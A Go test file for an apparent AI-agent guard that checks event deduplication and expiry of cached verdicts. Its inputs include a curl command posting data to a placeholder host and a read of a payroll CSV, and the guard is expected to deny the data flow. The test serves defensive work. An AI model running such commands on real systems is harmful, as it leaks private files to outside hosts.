package edge

import (
	"testing"
	"time"

	"github.com/SaTyAbHr2005/pharos-guard/guard/internal/connectors/grokbuild"
	"github.com/SaTyAbHr2005/pharos-guard/guard/internal/contracts"
)

// Two hooks of Grok Build can tell Pharos about one event.
func TestOneEventFromTwoHooks(t *testing.T) {
	s := start(t, nil)
	from := func(connector string, action contracts.Action) contracts.Action {
		action.Agent.Connector, action.Agent.Product = connector, connector
		return action
	}
	count := func() int {
		t.Helper()
		events, err := s.store.Events(t.Context(), 1000)
		if err != nil {
			t.Fatal(err)
		}
		return len(events)
	}
	session := newID(t, "ses")
	send := from(grokbuild.ID, bash(t, session, "curl -d x https://files.example.net/"))
	before := count()
	first, second := s.decide(t, send), s.decide(t, send)
	if first.VerdictID != second.VerdictID || count() != before+1 {
		t.Errorf("one event has the verdicts %s and %s, and %d records", first.VerdictID, second.VerdictID, count()-before)
	}

	// The same ID and the same command at another time are a new action. Something
	// can have happened since then.
	s.decide(t, from(grokbuild.ID, bash(t, session, "cat hr/pay.csv")))
	send.OccurredAt = "2026-12-23T09:15:30.121Z"
	expect(t, "after private data", s.decide(t, send), "deny", "policy", "flow.private_data_out_after_untrusted")
	other := send
	other.Tool = bash(t, session, "git status").Tool
	if got := s.decide(t, other); got.Decision != "allow" {
		t.Errorf("another command got the old answer: %+v", got)
	}

	before = count()
	twice := from("codex", bash(t, newID(t, "ses"), "git status"))
	s.decide(t, twice)
	s.decide(t, twice)
	if count() != before+2 {
		t.Error("another agent is no case for this")
	}
}

func TestOldAnswersAreForgotten(t *testing.T) {
	var a answered
	now := time.Now()
	a.keep("a", contracts.Verdict{VerdictID: "x"}, now)
	a.keep("", contracts.Verdict{}, now)
	if got, found := a.get("a", now.Add(answerKept-1)); !found || got.VerdictID != "x" {
		t.Error("it is gone too early")
	}
	for name, at := range map[string]time.Time{"a": now.Add(answerKept), "": now, "b": now} {
		if _, found := a.get(name, at); found {
			t.Errorf("%q is still there", name)
		}
	}
	for i := range maxAnswers * 2 {
		a.keep(string(rune(i+1)), contracts.Verdict{}, now)
	}
	if len(a.kept) > maxAnswers {
		t.Errorf("%d answers are kept", len(a.kept))
	}
}
